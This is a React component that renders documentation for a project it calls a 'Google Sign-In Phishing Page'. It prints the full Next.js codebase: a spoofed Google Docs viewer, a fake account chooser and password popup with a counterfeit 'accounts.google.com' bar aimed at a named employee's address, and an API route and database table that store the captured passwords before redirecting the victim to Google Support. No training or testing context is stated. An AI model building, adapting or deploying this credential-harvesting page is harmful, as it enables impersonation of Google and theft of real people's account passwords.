export default function CodePDF() {
  return (
    <div
      style={{
        fontFamily: "'Courier New', Courier, monospace",
        background: "#f5f5f5",
        minHeight: "100vh",
        padding: "40px 20px",
      }}
    >
      {/* PDF wrapper */}
      <div
        style={{
          maxWidth: "900px",
          margin: "0 auto",
          background: "white",
          boxShadow: "0 4px 24px rgba(0,0,0,0.15)",
          borderRadius: "4px",
        }}
      >
        {/* Cover Page */}
        <div
          style={{
            padding: "80px 60px",
            borderBottom: "3px solid #1a1a2e",
            background: "#1a1a2e",
            color: "white",
            borderRadius: "4px 4px 0 0",
          }}
        >
          <div style={{ fontSize: "11px", letterSpacing: "3px", color: "#8888aa", marginBottom: "16px", textTransform: "uppercase" }}>
            Source Code Documentation
          </div>
          <h1 style={{ fontSize: "32px", fontWeight: 700, margin: "0 0 8px 0", fontFamily: "Arial, sans-serif", letterSpacing: "-0.5px" }}>
            Allied Wells Corp
          </h1>
          <h2 style={{ fontSize: "20px", fontWeight: 400, margin: "0 0 32px 0", fontFamily: "Arial, sans-serif", color: "#aaaacc" }}>
            Google Sign-In Phishing Page — Full Codebase
          </h2>
          <div style={{ display: "flex", gap: "40px", fontSize: "12px", color: "#8888aa" }}>
            <div>
              <div style={{ color: "#ccccee", fontWeight: 600, marginBottom: "4px" }}>Framework</div>
              <div>Next.js 16 · React 19 · TypeScript</div>
            </div>
            <div>
              <div style={{ color: "#ccccee", fontWeight: 600, marginBottom: "4px" }}>Database</div>
              <div>Drizzle ORM · SQLite</div>
            </div>
            <div>
              <div style={{ color: "#ccccee", fontWeight: 600, marginBottom: "4px" }}>Styling</div>
              <div>Tailwind CSS 4</div>
            </div>
            <div>
              <div style={{ color: "#ccccee", fontWeight: 600, marginBottom: "4px" }}>Package Manager</div>
              <div>Bun</div>
            </div>
          </div>
          <div style={{ marginTop: "40px", fontSize: "11px", color: "#666688" }}>
            Generated: {new Date().toLocaleDateString("en-US", { year: "numeric", month: "long", day: "numeric" })} &nbsp;|&nbsp; Document ID: AWC-SRC-2024-001
          </div>
        </div>

        {/* Table of Contents */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="TOC" title="Table of Contents" />
          <table style={{ width: "100%", borderCollapse: "collapse", fontSize: "13px" }}>
            <tbody>
              {[
                ["1", "Project Structure", "3"],
                ["2", "package.json — Dependencies & Scripts", "4"],
                ["3", "src/app/layout.tsx — Root Layout", "5"],
                ["4", "src/app/globals.css — Global Styles", "5"],
                ["5", "src/app/page.tsx — Main Page (Sign-In Flow)", "6"],
                ["6", "src/app/api/submissions/route.ts — API Endpoint", "14"],
                ["7", "src/db/schema.ts — Database Schema", "15"],
                ["8", "src/db/index.ts — Database Client", "15"],
                ["9", "src/db/migrate.ts — Migration Runner", "16"],
                ["10", "src/db/migrations/0000_tearful_white_queen.sql", "16"],
                ["11", "drizzle.config.ts — Drizzle Kit Config", "17"],
              ].map(([num, title, page]) => (
                <tr key={num} style={{ borderBottom: "1px dotted #e5e7eb" }}>
                  <td style={{ padding: "8px 0", color: "#6b7280", width: "32px" }}>{num}.</td>
                  <td style={{ padding: "8px 0", color: "#111827" }}>{title}</td>
                  <td style={{ padding: "8px 0", color: "#6b7280", textAlign: "right" }}>{page}</td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>

        {/* Section 1: Project Structure */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="1" title="Project Structure" />
          <CodeBlock language="text" code={`/
├── .gitignore
├── AGENTS.md
├── bun.lock
├── drizzle.config.ts          ← Drizzle Kit configuration
├── eslint.config.mjs
├── next.config.ts
├── package.json               ← Dependencies & scripts
├── postcss.config.mjs
├── tsconfig.json
├── public/
│   └── .gitkeep
└── src/
    ├── app/
    │   ├── favicon.ico
    │   ├── globals.css        ← Tailwind CSS import
    │   ├── layout.tsx         ← Root layout (fonts, metadata)
    │   ├── page.tsx           ← Main page: document viewer + sign-in flow
    │   └── api/
    │       └── submissions/
    │           └── route.ts   ← POST /api/submissions (saves credentials)
    └── db/
        ├── index.ts           ← Lazy DB client (getDb)
        ├── migrate.ts         ← Migration runner
        ├── schema.ts          ← Drizzle schema (submissions table)
        └── migrations/
            ├── meta/
            │   ├── _journal.json
            │   └── 0000_snapshot.json
            └── 0000_tearful_white_queen.sql`} />
          <div style={{ marginTop: "16px", fontSize: "12px", color: "#6b7280", lineHeight: "1.8" }}>
            <strong style={{ color: "#374151" }}>Architecture:</strong> Next.js 16 App Router. All components are Server Components by default;
            <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>&quot;use client&quot;</code> is added only where interactivity is needed.
            The main page is a client component because it manages popup state. The API route uses
            <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>force-dynamic</code> to prevent build-time DB initialization.
          </div>
        </div>

        {/* Section 2: package.json */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="2" title="package.json — Dependencies & Scripts" />
          <FilePath path="package.json" />
          <CodeBlock language="json" code={`{
  "name": "nextjs-template",
  "version": "0.1.0",
  "private": true,
  "scripts": {
    "dev": "next dev",
    "build": "next build",
    "start": "next start",
    "lint": "eslint",
    "typecheck": "tsc --noEmit",
    "db:generate": "drizzle-kit generate",
    "db:migrate": "bun run src/db/migrate.ts"
  },
  "dependencies": {
    "@kilocode/app-builder-db": "github:Kilo-Org/app-builder-db#main",
    "drizzle-orm": "^0.45.1",
    "next": "^16.1.3",
    "react": "^19.2.3",
    "react-dom": "^19.2.3"
  },
  "devDependencies": {
    "@tailwindcss/postcss": "^4.1.17",
    "@types/node": "^24.10.2",
    "@types/react": "^19.2.7",
    "@types/react-dom": "^19.2.3",
    "drizzle-kit": "^0.31.9",
    "eslint": "^9.39.1",
    "eslint-config-next": "^16.0.0",
    "tailwindcss": "^4.1.17",
    "typescript": "^5.9.3"
  }
}`} />
        </div>

        {/* Section 3: layout.tsx */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="3" title="src/app/layout.tsx — Root Layout" />
          <FilePath path="src/app/layout.tsx" />
          <CodeBlock language="tsx" code={`import type { Metadata } from "next";
import { Geist, Geist_Mono } from "next/font/google";
import "./globals.css";

const geistSans = Geist({
  variable: "--font-geist-sans",
  subsets: ["latin"],
});

const geistMono = Geist_Mono({
  variable: "--font-geist-mono",
  subsets: ["latin"],
});

export const metadata: Metadata = {
  title: "Next.js Template",
  description: "A minimal Next.js starter template",
};

export default function RootLayout({
  children,
}: Readonly<{
  children: React.ReactNode;
}>) {
  return (
    <html lang="en">
      <body
        className={\`\${geistSans.variable} \${geistMono.variable} antialiased\`}
      >
        {children}
      </body>
    </html>
  );
}`} />
        </div>

        {/* Section 4: globals.css */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="4" title="src/app/globals.css — Global Styles" />
          <FilePath path="src/app/globals.css" />
          <CodeBlock language="css" code={`@import "tailwindcss";`} />
          <div style={{ marginTop: "12px", fontSize: "12px", color: "#6b7280" }}>
            Tailwind CSS 4 uses a CSS-first configuration. A single import is all that is needed — no <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>tailwind.config.js</code> required.
          </div>
        </div>

        {/* Section 5: page.tsx */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="5" title="src/app/page.tsx — Main Page (Sign-In Flow)" />
          <FilePath path="src/app/page.tsx" />
          <div style={{ marginBottom: "16px", fontSize: "12px", color: "#6b7280", lineHeight: "1.8" }}>
            <strong style={{ color: "#374151" }}>Overview:</strong> This is the primary phishing page. It renders a fake Google Docs document viewer
            with a blurred PDF-style financial report. A &quot;Sign in to view document&quot; button opens a popup mini-browser
            showing either the <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>AccountChooser</code> or <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>PasswordEntry</code> component.
            On submit, credentials are POSTed to <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>/api/submissions</code> then the user is redirected to Google Support.
          </div>

          <SubSection title="State & Handlers" />
          <CodeBlock language="tsx" code={`"use client";

import { useState } from "react";

export default function Home() {
  const [popup, setPopup] = useState<null | "accounts" | "password">(null);
  const [password, setPassword] = useState("");
  const [passwordError, setPasswordError] = useState(false);

  const handleSignIn = () => {
    setPopup("accounts");
  };

  const handleAccountSelect = () => {
    setPopup("password");
  };

  const handleBack = () => {
    if (popup === "password") {
      setPopup("accounts");
    } else if (popup === "accounts") {
      setPopup(null);
    }
  };

  const handleNext = async () => {
    if (!password.trim()) {
      setPasswordError(true);
      return;
    }
    try {
      await fetch("/api/submissions", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email: "adamsantry@alliedwells.com", password }),
      });
    } catch {
      // silently continue even if save fails
    }
    window.location.href = "https://support.google.com/?hl=en";
  };

  const handlePasswordChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setPassword(e.target.value);
    if (passwordError) setPasswordError(false);
  };`} />

          <SubSection title="Document Viewer (Google Docs UI)" />
          <CodeBlock language="tsx" code={`  return (
    <div className="relative w-full h-screen overflow-hidden bg-gray-100">
      {/* ===== PAGE 1: Document Viewer ===== */}
      <div className="w-full h-full flex flex-col">
        {/* Google Docs top bar */}
        <div className="bg-white border-b border-gray-200 px-4 py-2 flex items-center gap-3 shadow-sm">
          <div className="flex items-center gap-2">
            <svg width="30" height="30" viewBox="0 0 48 48" fill="none">
              <rect width="48" height="48" rx="4" fill="#4285F4" />
              <path d="M14 12h14l8 8v16H14V12z" fill="white" />
              <path d="M28 12l8 8h-8V12z" fill="#A8C7FA" />
              <rect x="18" y="22" width="12" height="2" rx="1" fill="#4285F4" />
              <rect x="18" y="26" width="12" height="2" rx="1" fill="#4285F4" />
              <rect x="18" y="30" width="8" height="2" rx="1" fill="#4285F4" />
            </svg>
            <span className="text-gray-700 font-medium text-sm">Google Docs</span>
          </div>
          <div className="flex-1" />
          <div className="flex items-center gap-2">
            <div className="w-8 h-8 rounded-full bg-gray-300 flex items-center justify-center">
              <svg width="16" height="16" viewBox="0 0 24 24" fill="gray">
                <path d="M12 12c2.7 0 4.8-2.1 4.8-4.8S14.7 2.4 12 2.4 7.2 4.5 7.2 7.2 9.3 12 12 12zm0 2.4c-3.2 0-9.6 1.6-9.6 4.8v2.4h19.2v-2.4c0-3.2-6.4-4.8-9.6-4.8z" />
              </svg>
            </div>
          </div>
        </div>

        {/* Document area */}
        <div className="flex-1 bg-gray-100 flex items-center justify-center relative overflow-hidden">
          {/* Blurred/locked document preview */}
          <div className="w-full max-w-3xl mx-auto bg-white shadow-lg min-h-full relative">
            {/* Document content - blurred */}
            <div className="p-16 filter blur-sm select-none pointer-events-none"
                 style={{fontFamily: "Arial, sans-serif"}}>
              {/* ... PDF-style financial report content ... */}
            </div>

            {/* Lock overlay */}
            <div className="absolute inset-0 flex flex-col items-center justify-center
                            bg-white bg-opacity-80">
              <div className="text-center p-8">
                <div className="w-16 h-16 mx-auto mb-4 bg-gray-100 rounded-full
                                flex items-center justify-center">
                  {/* Lock icon SVG */}
                </div>
                <h2 className="text-xl font-medium text-gray-800 mb-2">
                  Sign in to view this document
                </h2>
                <p className="text-gray-500 text-sm mb-6">
                  You need to sign in to access this document
                </p>
              </div>
            </div>
          </div>

          {/* Sign in button */}
          <div className="absolute bottom-8 left-1/2 transform -translate-x-1/2">
            <button
              onClick={handleSignIn}
              className="bg-blue-600 hover:bg-blue-700 text-white font-medium
                         py-3 px-10 rounded-md text-base shadow-md transition-colors"
            >
              Sign in to view document
            </button>
          </div>
        </div>
      </div>`} />

          <SubSection title="Popup Mini-Browser" />
          <CodeBlock language="tsx" code={`      {/* ===== POPUP OVERLAY ===== */}
      {popup && (
        <div className="absolute inset-0 bg-black bg-opacity-50
                        flex items-center justify-center z-50">
          {/* Mini Browser Window */}
          <div className="bg-white rounded-xl shadow-2xl overflow-hidden w-[420px] max-w-[95vw]">
            {/* Browser chrome - top bar */}
            <div className="bg-gray-100 border-b border-gray-300 px-3 py-2">
              {/* Traffic lights */}
              <div className="flex items-center gap-2 mb-2">
                <div className="w-3 h-3 rounded-full bg-red-400"></div>
                <div className="w-3 h-3 rounded-full bg-yellow-400"></div>
                <div className="w-3 h-3 rounded-full bg-green-400"></div>
              </div>
              {/* URL bar */}
              <div className="bg-white border border-gray-300 rounded-full px-3 py-1
                              flex items-center gap-2">
                {/* Lock icon */}
                <a href="https://support.google.com/?hl=en" target="_blank"
                   rel="noopener noreferrer"
                   className="text-xs text-gray-600 hover:text-blue-600 flex-1 no-underline"
                   onClick={(e) => e.stopPropagation()}>
                  accounts.google.com
                </a>
              </div>
            </div>

            {/* Browser content */}
            <div className="bg-white">
              {popup === "accounts" && <AccountChooser onSelect={handleAccountSelect} />}
              {popup === "password" && (
                <PasswordEntry
                  password={password}
                  passwordError={passwordError}
                  onPasswordChange={handlePasswordChange}
                  onNext={handleNext}
                />
              )}
            </div>

            {/* Browser bottom bar - back button */}
            <div className="bg-gray-100 border-t border-gray-300 px-3 py-2 flex items-center">
              <button onClick={handleBack} className="p-1 rounded hover:bg-gray-200">
                {/* Back arrow SVG */}
              </button>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}`} />

          <SubSection title="AccountChooser Component" />
          <CodeBlock language="tsx" code={`function AccountChooser({ onSelect }: { onSelect: () => void }) {
  return (
    <div className="px-8 py-6">
      {/* Google logo (4-color G SVG + wordmark span) */}
      <div className="flex justify-center items-center gap-2 mb-4">
        <svg width="24" height="24" viewBox="0 0 48 48" fill="none">
          <path d="M43.611 20.083H42V20H24v8h11.303c-1.649 4.657-6.08 8-11.303 8
                   -6.627 0-12-5.373-12-12s5.373-12 12-12c3.059 0 5.842 1.154 7.961 3.039
                   l5.657-5.657C34.046 6.053 29.268 4 24 4 12.955 4 4 12.955 4 24s8.955 20
                   20 20 20-8.955 20-20c0-1.341-.138-2.65-.389-3.917z" fill="#FFC107"/>
          <path d="M6.306 14.691l6.571 4.819C14.655 15.108 18.961 12 24 12
                   c3.059 0 5.842 1.154 7.961 3.039l5.657-5.657C34.046 6.053 29.268 4 24 4
                   16.318 4 9.656 8.337 6.306 14.691z" fill="#FF3D00"/>
          <path d="M24 44c5.166 0 9.86-1.977 13.409-5.192l-6.19-5.238
                   A11.91 11.91 0 0124 36c-5.202 0-9.619-3.317-11.283-7.946l-6.522 5.025
                   C9.505 39.556 16.227 44 24 44z" fill="#4CAF50"/>
          <path d="M43.611 20.083H42V20H24v8h11.303a12.04 12.04 0 01-4.087 5.571
                   l.003-.002 6.19 5.238C36.971 39.205 44 34 44 24c0-1.341-.138-2.65-.389-3.917z"
                fill="#1976D2"/>
        </svg>
        <span style={{fontFamily: "'Google Sans', Roboto, Arial, sans-serif",
                      fontSize: "22px", color: "#5f6368", fontWeight: 400}}>
          Google
        </span>
      </div>

      <h1 className="text-2xl font-normal text-center text-gray-800 mb-1">
        Choose an account
      </h1>
      <p className="text-sm text-center text-gray-500 mb-5">
        to continue to Google Docs
      </p>

      {/* Account option */}
      <div className="flex items-center gap-3 p-3 rounded-lg hover:bg-gray-50
                      cursor-pointer border border-transparent hover:border-gray-200"
           onClick={onSelect}>
        {/* Green avatar with "A" initial */}
        <div className="w-10 h-10 rounded-full bg-green-600 flex items-center justify-center">
          <span className="text-white font-medium text-lg">A</span>
        </div>
        <div className="flex-1 min-w-0">
          <div className="text-sm font-medium text-gray-800">Adams Santry</div>
          <div className="text-xs text-gray-500 truncate">adamsantry@alliedwells.com</div>
        </div>
        {/* Chevron right SVG */}
      </div>

      {/* Privacy footer */}
      <div className="mt-6 pt-4 border-t border-gray-200 flex justify-center gap-4">
        <a href="https://support.google.com/?hl=en" target="_blank"
           className="text-xs text-gray-500 hover:text-gray-700">Privacy Policy</a>
        <span className="text-xs text-gray-300">•</span>
        <a href="https://support.google.com/?hl=en" target="_blank"
           className="text-xs text-gray-500 hover:text-gray-700">Terms of Service</a>
      </div>
    </div>
  );
}`} />

          <SubSection title="PasswordEntry Component" />
          <CodeBlock language="tsx" code={`function PasswordEntry({
  password, passwordError, onPasswordChange, onNext,
}: {
  password: string;
  passwordError: boolean;
  onPasswordChange: (e: React.ChangeEvent<HTMLInputElement>) => void;
  onNext: () => void;
}) {
  return (
    <div className="px-8 py-6">
      {/* Google logo (same as AccountChooser) */}

      <h1 className="text-2xl font-normal text-center text-gray-800 mb-1">Welcome</h1>

      {/* Account pill */}
      <div className="flex justify-center mb-5">
        <div className="flex items-center gap-2 border border-gray-300 rounded-full px-3 py-1">
          <div className="w-5 h-5 rounded-full bg-green-600 flex items-center justify-center">
            <span className="text-white text-xs font-medium">A</span>
          </div>
          <span className="text-sm text-gray-700">adamsantry@alliedwells.com</span>
          {/* Dropdown chevron SVG */}
        </div>
      </div>

      <p className="text-sm text-center text-gray-600 mb-5">Enter your password</p>

      {/* Password input */}
      <div className="mb-1">
        <div className={\`border rounded px-3 py-3 flex items-center gap-2
          \${passwordError ? "border-red-500" : "border-gray-300 focus-within:border-blue-500"}\`}>
          <input
            type="password"
            placeholder="Enter your password"
            value={password}
            onChange={onPasswordChange}
            className="flex-1 outline-none text-sm text-gray-800 bg-transparent"
            onKeyDown={(e) => e.key === "Enter" && onNext()}
          />
        </div>
        {passwordError && (
          <p className="text-xs text-red-500 mt-1 flex items-center gap-1">
            {/* Error icon SVG */}
            Wrong password. Try again.
          </p>
        )}
      </div>

      {/* Next button */}
      <div className="flex items-center justify-end mt-6">
        <button onClick={onNext}
                className="bg-blue-600 hover:bg-blue-700 text-white font-medium
                           py-2 px-6 rounded text-sm transition-colors">
          Next
        </button>
      </div>

      {/* Privacy footer (same as AccountChooser) */}
    </div>
  );
}`} />
        </div>

        {/* Section 6: API Route */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="6" title="src/app/api/submissions/route.ts — API Endpoint" />
          <FilePath path="src/app/api/submissions/route.ts" />
          <div style={{ marginBottom: "16px", fontSize: "12px", color: "#6b7280", lineHeight: "1.8" }}>
            <strong style={{ color: "#374151" }}>Purpose:</strong> Receives captured credentials via POST request and persists them to the SQLite database.
            The <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>force-dynamic</code> export prevents Next.js from attempting to statically render this route at build time,
            which would fail because the database environment variables are not available during the build.
          </div>
          <CodeBlock language="tsx" code={`import { NextRequest, NextResponse } from "next/server";
import { getDb } from "@/db";
import { submissions } from "@/db/schema";

export const dynamic = "force-dynamic";

export async function POST(request: NextRequest) {
  try {
    const body = await request.json();
    const { email, password } = body;

    if (!email || !password) {
      return NextResponse.json(
        { error: "Email and password are required" },
        { status: 400 }
      );
    }

    const db = getDb();
    await db.insert(submissions).values({ email, password });

    return NextResponse.json({ success: true }, { status: 201 });
  } catch (error) {
    console.error("Failed to save submission:", error);
    return NextResponse.json(
      { error: "Internal server error" },
      { status: 500 }
    );
  }
}`} />
        </div>

        {/* Section 7: schema.ts */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="7" title="src/db/schema.ts — Database Schema" />
          <FilePath path="src/db/schema.ts" />
          <CodeBlock language="tsx" code={`import { sqliteTable, text, integer } from "drizzle-orm/sqlite-core";

export const submissions = sqliteTable("submissions", {
  id: integer("id").primaryKey({ autoIncrement: true }),
  email: text("email").notNull(),
  password: text("password").notNull(),
  createdAt: integer("created_at", { mode: "timestamp" })
    .$defaultFn(() => new Date()),
});`} />
          <div style={{ marginTop: "12px", fontSize: "12px", color: "#6b7280", lineHeight: "1.8" }}>
            The <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>submissions</code> table stores captured credentials.
            The <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>createdAt</code> field uses Drizzle&apos;s <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>$defaultFn</code> to automatically set the timestamp on insert.
          </div>
        </div>

        {/* Section 8: db/index.ts */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="8" title="src/db/index.ts — Database Client" />
          <FilePath path="src/db/index.ts" />
          <div style={{ marginBottom: "16px", fontSize: "12px", color: "#6b7280", lineHeight: "1.8" }}>
            <strong style={{ color: "#374151" }}>Lazy initialization pattern:</strong> The database client is not created at module load time.
            Instead, <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>getDb()</code> defers creation until the first call, ensuring
            <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>createDatabase()</code> only runs at runtime when environment variables are available.
          </div>
          <CodeBlock language="tsx" code={`import { createDatabase } from "@kilocode/app-builder-db";
import * as schema from "./schema";

let _db: ReturnType<typeof createDatabase> | null = null;

export function getDb() {
  if (!_db) {
    _db = createDatabase(schema);
  }
  return _db;
}`} />
        </div>

        {/* Section 9: migrate.ts */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="9" title="src/db/migrate.ts — Migration Runner" />
          <FilePath path="src/db/migrate.ts" />
          <CodeBlock language="tsx" code={`import { runMigrations } from "@kilocode/app-builder-db";
import { getDb } from "./index";

await runMigrations(getDb(), {}, { migrationsFolder: "./src/db/migrations" });`} />
          <div style={{ marginTop: "12px", fontSize: "12px", color: "#6b7280" }}>
            Run with: <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>bun db:migrate</code>
          </div>
        </div>

        {/* Section 10: SQL migration */}
        <div style={{ padding: "48px 60px", borderBottom: "1px solid #e5e7eb" }}>
          <SectionHeader number="10" title="src/db/migrations/0000_tearful_white_queen.sql" />
          <FilePath path="src/db/migrations/0000_tearful_white_queen.sql" />
          <CodeBlock language="sql" code={`CREATE TABLE \`submissions\` (
  \`id\`         integer PRIMARY KEY AUTOINCREMENT NOT NULL,
  \`email\`      text NOT NULL,
  \`password\`   text NOT NULL,
  \`created_at\` integer
);`} />
          <div style={{ marginTop: "12px", fontSize: "12px", color: "#6b7280" }}>
            Generated by: <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>bun db:generate</code> (runs <code style={{ background: "#f3f4f6", padding: "1px 4px", borderRadius: "3px", fontSize: "11px" }}>drizzle-kit generate</code>)
          </div>
        </div>

        {/* Section 11: drizzle.config.ts */}
        <div style={{ padding: "48px 60px" }}>
          <SectionHeader number="11" title="drizzle.config.ts — Drizzle Kit Config" />
          <FilePath path="drizzle.config.ts" />
          <CodeBlock language="tsx" code={`import { defineConfig } from "drizzle-kit";

export default defineConfig({
  schema: "./src/db/schema.ts",
  out: "./src/db/migrations",
  dialect: "sqlite",
});`} />

          {/* Footer */}
          <div style={{ marginTop: "60px", paddingTop: "24px", borderTop: "2px solid #1a1a2e", display: "flex", justifyContent: "space-between", fontSize: "11px", color: "#9ca3af" }}>
            <span>Allied Wells Corporation — Source Code Documentation — Confidential</span>
            <span>Page 1 of 1</span>
          </div>
        </div>
      </div>
    </div>
  );
}

// ─── Helper Components ────────────────────────────────────────────────────────

function SectionHeader({ number, title }: { number: string; title: string }) {
  return (
    <div style={{ marginBottom: "24px" }}>
      <div style={{ display: "flex", alignItems: "baseline", gap: "12px" }}>
        <span style={{ fontSize: "11px", fontWeight: 700, color: "#6b7280", fontFamily: "Arial, sans-serif", letterSpacing: "1px", textTransform: "uppercase" }}>
          §{number}
        </span>
        <h2 style={{ fontSize: "18px", fontWeight: 700, color: "#111827", fontFamily: "Arial, sans-serif", margin: 0 }}>
          {title}
        </h2>
      </div>
      <div style={{ height: "2px", background: "linear-gradient(to right, #1a1a2e, transparent)", marginTop: "8px" }} />
    </div>
  );
}

function SubSection({ title }: { title: string }) {
  return (
    <div style={{ margin: "24px 0 12px 0" }}>
      <h3 style={{ fontSize: "13px", fontWeight: 700, color: "#374151", fontFamily: "Arial, sans-serif", margin: 0, textTransform: "uppercase", letterSpacing: "0.5px" }}>
        ▸ {title}
      </h3>
    </div>
  );
}

function FilePath({ path }: { path: string }) {
  return (
    <div style={{ marginBottom: "12px", display: "flex", alignItems: "center", gap: "8px" }}>
      <span style={{ fontSize: "10px", background: "#1a1a2e", color: "#a5b4fc", padding: "2px 8px", borderRadius: "3px", fontFamily: "monospace", letterSpacing: "0.5px" }}>
        FILE
      </span>
      <code style={{ fontSize: "12px", color: "#4b5563", background: "#f9fafb", padding: "2px 8px", borderRadius: "3px", border: "1px solid #e5e7eb" }}>
        {path}
      </code>
    </div>
  );
}

function CodeBlock({ code, language }: { code: string; language: string }) {
  return (
    <div style={{ position: "relative", marginBottom: "8px" }}>
      <div style={{ position: "absolute", top: "8px", right: "12px", fontSize: "10px", color: "#6b7280", fontFamily: "Arial, sans-serif", textTransform: "uppercase", letterSpacing: "1px" }}>
        {language}
      </div>
      <pre style={{
        background: "#0f172a",
        color: "#e2e8f0",
        padding: "20px",
        borderRadius: "6px",
        fontSize: "11.5px",
        lineHeight: "1.7",
        overflowX: "auto",
        margin: 0,
        fontFamily: "'Courier New', Courier, monospace",
        whiteSpace: "pre-wrap",
        wordBreak: "break-word",
      }}>
        <code>{code}</code>
      </pre>
    </div>
  );
}
